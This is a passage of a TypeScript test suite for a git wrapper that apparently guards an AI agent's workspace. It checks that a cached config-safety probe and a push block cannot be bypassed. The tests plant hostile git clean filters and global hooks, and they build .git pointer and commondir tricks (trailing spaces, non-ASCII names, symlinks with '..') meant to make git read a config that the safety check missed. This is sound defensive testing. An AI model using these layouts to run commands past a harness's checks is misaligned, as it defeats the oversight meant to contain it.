      expect(probe.probes()).toBe(i);
    }
    write(extra, `[filter "evil"]\n\tclean = ${trap("c5")}\n`);
    write(join(repo, "a.txt"), "two\n");
    await plainMayFail(repo, "add", "-A");
    expect(ran("c5"), "control run should fire the clean filter").toBe(true);
    clearMarker("c5");
    write(join(repo, "a.txt"), "three\n");
    value(await probe.git.addAll(repo));
    expect(ran("c5"), "the clean filter must not run").toBe(false);
    // `addAll` makes more than one git call, and each one probes.
    expect(probe.probes()).toBeGreaterThan(3);
  });

  it("an includeIf in the repo config also probes every call", SLOW, async () => {
    await plain(repo, "config", `includeIf.gitdir:${repo}/.path`, "extra.config");
    write(join(repo, ".git", "extra.config"), "");
    const probe = counting();
    for (let i = 1; i <= 3; i++) {
      value(await probe.git.status(repo));
      expect(probe.probes()).toBe(i);
    }
  });

  it("a symlinked config is never cached, and a change of its target is caught", SLOW, async () => {
    const config = join(repo, ".git", "config");
    const target = join(root, "real-config");
    writeFileSync(target, readFileSync(config));
    rmSync(config);
    symlinkSync(target, config);
    const probe = counting();
    for (let i = 1; i <= 3; i++) {
      value(await probe.git.status(repo));
      expect(probe.probes()).toBe(i);
    }
    write(join(repo, ".gitattributes"), "* filter=evil\n");
    writeFileSync(target, `${readFileSync(target, "utf8")}[filter "evil"]\n\tclean = ${trap("c6")}\n`);
    write(join(repo, "a.txt"), "two\n");
    await plainMayFail(repo, "add", "-A");
    expect(ran("c6"), "control run should fire the clean filter").toBe(true);
    clearMarker("c6");
    write(join(repo, "a.txt"), "three\n");
    value(await probe.git.addAll(repo));
    expect(ran("c6"), "the clean filter must not run").toBe(false);
  });

  it("a config over the size limit is never cached", SLOW, async () => {
    write(join(repo, ".git", "config"), `${readFileSync(join(repo, ".git", "config"), "utf8")}# ${"x".repeat(256 * 1024)}\n`);
    const probe = counting();
    for (let i = 1; i <= 2; i++) {
      value(await probe.git.status(repo));
      expect(probe.probes()).toBe(i);
    }
  });

  it("a stable repo probes once for many calls, whatever the command", SLOW, async () => {
    const probe = counting();
    for (let i = 0; i < 5; i++) value(await probe.git.status(repo));
    value(await probe.git.addAll(repo));
    value(await probe.git.diffCachedNumstat(repo));
    expect(probe.probes()).toBe(1);
  });

  it("blockPush changes the worktree's config, so the next call there probes again, and a clean filter set before the block does not run", SLOW, async () => {
    const wt = await linked("wt");
    const probe = counting();
    await plain(repo, "config", "filter.evil.clean", trap("block-clean"));
    write(join(wt, ".gitattributes"), "* filter=evil\n");
    value(await probe.git.status(wt));
    value(await probe.git.blockPush(repo, wt));
    const blocked = probe.probes();
    write(join(wt, "a.txt"), "two\n");
    await plainMayFail(wt, "add", "-A");
    expect(ran("block-clean"), "control run should fire the clean filter").toBe(true);
    clearMarker("block-clean");
    write(join(wt, "a.txt"), "three\n");
    value(await probe.git.addAll(wt));
    expect(ran("block-clean"), "the clean filter must not run").toBe(false);
    expect(probe.probes()).toBe(blocked + 1);
    value(await probe.git.status(wt));
    expect(probe.probes(), "the second call after the block uses the stored result").toBe(blocked + 1);
  });

  it("a blockPush that leaves every config file as it was does not make the next call probe", SLOW, async () => {
    const origin = join(root, "origin5.git");
    mkdirSync(origin);
    await plain(origin, "init", "-q", "--bare", "-b", "main");
    await plain(repo, "remote", "add", "origin", origin);
    await plain(repo, "push", "origin", "HEAD:refs/heads/main");
    const layout = join(root, "orders-api");
    mkdirSync(layout);
    await plain(layout, "clone", "-q", "--bare", origin, ".bare");
    const mainTree = join(layout, "main");
    await plain(join(layout, ".bare"), "worktree", "add", "-q", mainTree, "main");
    const other = join(root, "wt-bare");
    await plain(mainTree, "worktree", "add", "-q", "-b", "item-bare", other);
    const probe = counting();
    value(await probe.git.status(mainTree));
    const first = probe.probes();
    value(await probe.git.blockPush(mainTree, other));
    value(await probe.git.status(mainTree));
    expect(probe.probes()).toBe(first);
  });

  it("a worktree made with a push block before its checkout probes the new worktree once, with the block in place", SLOW, async () => {
    const probe = counting();
    value(await probe.git.status(repo));
    expect(probe.probes()).toBe(1);
    const wt = join(root, "wt-block");
    const seen: { checkedOut?: boolean; blocked?: boolean } = {};
    value(
      await probe.git.worktreeAdd(repo, wt, "item-block", "main", async () => {
        seen.checkedOut = existsSync(join(wt, "a.txt"));
        const blocked = await probe.git.blockPush(repo, wt);
        seen.blocked = readFileSync(join(repo, ".git", "worktrees", "wt-block", "config.worktree"), "utf8").includes("tokama-no-push");
        return blocked;
      }),
    );
    expect(seen).toEqual({ checkedOut: false, blocked: true });
    expect(existsSync(join(wt, "a.txt"))).toBe(true);
    // The one probe of the new worktree came after the block: the next call there is served from it.
    expect(probe.probes()).toBe(2);
    value(await probe.git.status(wt));
    expect(probe.probes()).toBe(2);
  });

  it("a worktree whose step before the checkout fails is returned as the failure, with nothing checked out", SLOW, async () => {
    const wt = join(root, "wt-fail");
    const failed = await git.worktreeAdd(repo, wt, "item-fail", "main", async () => ({ ok: false, error: { reason: "failed", args: [], exitCode: 1, message: "no block" } }));
    expect(failed).toMatchObject({ ok: false, error: { message: "no block" } });
    expect(existsSync(join(wt, "a.txt"))).toBe(false);
  });

  it("a result is reused for 60 s on the injected clock, not longer", SLOW, async () => {
    const clock = manualClock(1_000_000);
    const probe = counting({ clock });
    value(await probe.git.status(repo));
    clock.advance(60_000);
    value(await probe.git.status(repo));
    expect(probe.probes()).toBe(1);
    clock.advance(1);
    value(await probe.git.status(repo));
    expect(probe.probes()).toBe(2);
    value(await probe.git.status(repo));
    expect(probe.probes()).toBe(2);
  });

  it.skipIf(!configHooks)("a config hook added to the global config after a probe is off at the first call more than 60 s later", SLOW, async () => {
    const clock = manualClock(1_000_000);
    const probe = counting({ clock });
    value(await probe.git.status(repo));
    expect(probe.probes()).toBe(1);
    // Global config is outside the fingerprint: only the age of the stored result bounds it.
    await plain(repo, "config", "--global", "hook.idx.command", trap("global-hook"));
    await plain(repo, "config", "--global", "hook.idx.event", "post-index-change");
    write(join(repo, "a.txt"), "two\n");
    await plain(repo, "add", "-A");
    expect(ran("global-hook"), "control run should fire the hook").toBe(true);
    clearMarker("global-hook");
    clock.advance(60_001);
    write(join(repo, "a.txt"), "three\n");
    value(await probe.git.addAll(repo));
    expect(ran("global-hook"), "the hook must not run").toBe(false);
    expect(probe.probes()).toBe(2);
  });

  it("a config that changes while it is probed is used for that call and not stored", SLOW, async () => {
    let changes = 1;
    const probe = counting({
      onProbe: () => {
        if (changes-- > 0) appendFileSync(join(repo, ".git", "config"), "# changed during the probe\n");
      },
    });
    value(await probe.git.status(repo));
    expect(probe.probes()).toBe(1);
    value(await probe.git.status(repo));
    expect(probe.probes()).toBe(2);
    value(await probe.git.status(repo));
    expect(probe.probes()).toBe(2);
  });

  it("an unsafe-config result is never stored", SLOW, async () => {
    write(join(repo, ".git", "config"), `${readFileSync(join(repo, ".git", "config"), "utf8")}[filter "a=b"]\n\tclean = x\n`);
    const probe = counting();
    for (let i = 1; i <= 3; i++) {
      expect(await probe.git.status(repo)).toMatchObject({ ok: false, error: { reason: "unsafe-config" } });
      expect(probe.probes()).toBe(i);
    }
  });

  it("a repo with no .git entry (a subfolder) is never cached", SLOW, async () => {
    mkdirSync(join(repo, "sub"));
    const probe = counting();
    for (let i = 1; i <= 2; i++) {
      value(await probe.git.status(join(repo, "sub")));
      expect(probe.probes()).toBe(i);
    }
  });

  it("a config that goes back to its first bytes after a probe that saw other bytes is not served from the cache", SLOW, async () => {
    const config = join(repo, ".git", "config");
    const withFilter = `${readFileSync(config, "utf8")}[filter "evil"]\n\tclean = ${trap("c7")}\n`;
    const without = readFileSync(config, "utf8");
    write(config, withFilter);
    write(join(repo, ".gitattributes"), "* filter=evil\n");
    let first = true;
    // The first probe reads a config without the filter; the fingerprint before it is the one with the filter.
    const probe = counting({
      onProbe: () => {
        if (first) write(config, without);
        first = false;
      },
    });
    value(await probe.git.status(repo));
    write(config, withFilter);
    write(join(repo, "a.txt"), "two\n");
    await plainMayFail(repo, "add", "-A");
    expect(ran("c7"), "control run should fire the clean filter").toBe(true);
    clearMarker("c7");
    write(join(repo, "a.txt"), "three\n");
    value(await probe.git.addAll(repo));
    expect(ran("c7"), "the clean filter must not run").toBe(false);
  });

  it("a clock that goes back invalidates the stored result", SLOW, async () => {
    let now = 1_000_000;
    const probe = counting({ clock: { ...manualClock(), now: () => now } });
    value(await probe.git.status(repo));
    now = 500_000;
    value(await probe.git.status(repo));
    expect(probe.probes()).toBe(2);
  });

  it("only 64 repos are kept: the oldest go first", SLOW, async () => {
    const dirs: string[] = [];
    for (let i = 0; i < 66; i++) {
      const dir = join(root, `many-${i}`);
      mkdirSync(dir);
      await plain(dir, "init", "-q");
      dirs.push(dir);
    }
    const probe = counting();
    for (const dir of dirs) value(await probe.git.status(dir));
    expect(probe.probes()).toBe(66);
    for (const dir of dirs.slice(0, 3)) value(await probe.git.status(dir));
    expect(probe.probes()).toBe(69);
    // The last ones are still kept.
    value(await probe.git.status(dirs[65]!));
    expect(probe.probes()).toBe(69);
  });

  it("an include in config.worktree only also probes every call", SLOW, async () => {
    const wt = await linked("wt");
    const admin = join(repo, ".git", "worktrees", "wt");
    write(join(admin, "extra.config"), "[core]\n\tabbrev = 7\n");
    await plain(wt, "config", "--worktree", "include.path", "extra.config");
    const probe = counting();
    for (let i = 1; i <= 3; i++) {
      value(await probe.git.status(wt));
      expect(probe.probes()).toBe(i);
    }
  });

  describe("a .git pointer or commondir that git reads as another folder than a text parse does", () => {
    /**
     * A linked worktree `wt` whose clean filter is off in the real config. After one call that is
     * cached if it can be, `layout` points git at a folder the agent made (it returns the config file
     * git now reads there), the filter is armed in that file, and the next calls must not run it.
     * A control run of plain git shows the layout does run it.
     */
    async function hostile(marker: string, layout: (wt: string, admin: string) => string): Promise<void> {
      const wt = await linked("wt");
      const admin = join(repo, ".git", "worktrees", "wt");
      write(join(wt, ".gitattributes"), "* filter=evil\n");
      await plain(wt, "add", ".gitattributes");
      await plain(wt, "commit", "-q", "-m", "attributes");
      const probe = counting();
      value(await probe.git.status(wt));
      const armed = layout(wt, admin);
      value(await probe.git.status(wt));
      appendFileSync(armed, `[filter "evil"]\n\tclean = ${trap(marker)}\n`);
      write(join(wt, "a.txt"), "two\n");
      await plainMayFail(wt, "add", "-A");
      expect(ran(marker), "control run should fire the clean filter").toBe(true);
      clearMarker(marker);
      write(join(wt, "a.txt"), "three\n");
      value(await probe.git.addAll(wt));
      expect(ran(marker), "the clean filter must not run").toBe(false);
    }
    /** A copy of the worktree's admin folder at `dir`, with an absolute commondir. */
    const copyAdmin = (admin: string, dir: string): string => {
      cpSync(admin, dir, { recursive: true });
      write(join(dir, "commondir"), `${join(repo, ".git")}\n`);
      return join(dir, "config.worktree");
    };

    for (const [name, tail] of [["a space", " "], ["a tab", "\t"]] as const) {
      it(`a pointer with ${name} at its end`, SLOW, async () => {
        await hostile("p1", (wt, admin) => {
          const armed = copyAdmin(admin, join(wt, `gd${tail}`));
          write(join(wt, ".git"), `gitdir: gd${tail}\n`);
          return armed;
        });
      });
    }

    it("a pointer with a non-ASCII name", SLOW, async () => {
      await hostile("p2", (wt, admin) => {
        const armed = copyAdmin(admin, join(wt, "gdé"));
        writeFileSync(join(wt, ".git"), Buffer.from("gitdir: gdé\n", "utf8"));
        return armed;
      });
    });

    it("a pointer with .. after a symlink", SLOW, async () => {
      await hostile("p3", (wt, admin) => {
        mkdirSync(join(wt, "fake", "deep"), { recursive: true });
        const armed = copyAdmin(admin, join(wt, "fake", "q"));
        symlinkSync(admin, join(wt, "q"));
        symlinkSync(join(wt, "fake", "deep"), join(wt, "s"));
        write(join(wt, ".git"), "gitdir: s/../q\n");
        return armed;
      });
    });

    it("a commondir of .. .. through a symlinked git dir (the shared config is the one git reads)", SLOW, async () => {
      await hostile("p4", (wt) => {
        symlinkSync(join(repo, ".git", "worktrees"), join(wt, "L"));
        write(join(wt, ".git"), "gitdir: L/wt\n");
        return join(repo, ".git", "config");
      });
    });

    it("a commondir with a space at its end", SLOW, async () => {
      await hostile("p5", (_wt, admin) => {
        const fake = join(repo, ".git", "worktrees", ".. ");
        const copy = join(root, "common-copy");
        cpSync(join(repo, ".git"), copy, { recursive: true, filter: (src) => !src.startsWith(join(repo, ".git", "worktrees")) });
        cpSync(copy, fake, { recursive: true });
        write(join(admin, "commondir"), "../.. \n");
        return join(fake, "config");
      });
    });
  });
});

describe("parsers", () => {
  it("parseStatus reads renames and paths with spaces", () => {
    expect(parseStatus("R  new name\0old name\0?? x y\0 M a\0")).toEqual([
      { index: "R", worktree: " ", path: "new name", origPath: "old name" },
      { index: "?", worktree: "?", path: "x y" },
      { index: " ", worktree: "M", path: "a" },
    ]);
    expect(parseStatus(" R new\0old\0C  copy\0src\0")).toEqual([
      { index: " ", worktree: "R", path: "new", origPath: "old" },
      { index: "C", worktree: " ", path: "copy", origPath: "src" },
    ]);
    expect(parseStatus("")).toEqual([]);
  });

  it("parseNumstat reads binary files and paths with tabs", () => {
    expect(parseNumstat("1\t2\ta\0-\t-\tb\tc\0")).toEqual([
      { path: "a", added: 1, removed: 2 },
      { path: "b\tc", added: null, removed: null },
    ]);
  });

  it("parseGitVersion reads release and vendor version strings", () => {
    expect(parseGitVersion("git version 2.54.0 (Apple Git-157)\n")).toEqual({ major: 2, minor: 54 });
    expect(parseGitVersion("git version 2.43.0.windows.1")).toEqual({ major: 2, minor: 43 });
    expect(parseGitVersion("git version 3.0.0-rc1")).toEqual({ major: 3, minor: 0 });
    expect(parseGitVersion("not git")).toBeUndefined();
  });

  it("supportsNoLazyFetch is true from git 2.44 and false for older or unreadable versions", () => {
    expect(supportsNoLazyFetch("git version 2.43.0")).toBe(false);
    expect(supportsNoLazyFetch("git version 2.43.99")).toBe(false);
    expect(supportsNoLazyFetch("git version 2.44.0")).toBe(true);
    expect(supportsNoLazyFetch("git version 2.54.0 (Apple Git-157)\n")).toBe(true);
    expect(supportsNoLazyFetch("git version 3.0.0-rc1")).toBe(true);
    expect(supportsNoLazyFetch("git version 1.99.0")).toBe(false);
    expect(supportsNoLazyFetch("")).toBe(false);
    expect(supportsNoLazyFetch("not git")).toBe(false);
  });

  it("parseWorktreeList reads bare, detached and branch entries", () => {
    expect(
      parseWorktreeList("worktree /r\0bare\0\0worktree /a\0HEAD abc\0detached\0\0worktree /b\0HEAD def\0branch refs/heads/x\0locked\0\0"),
    ).toEqual([
      { path: "/r", detached: false, bare: true },
      { path: "/a", head: "abc", detached: true, bare: false },
      { path: "/b", head: "def", branch: "refs/heads/x", detached: false, bare: false },
    ]);
  });
});
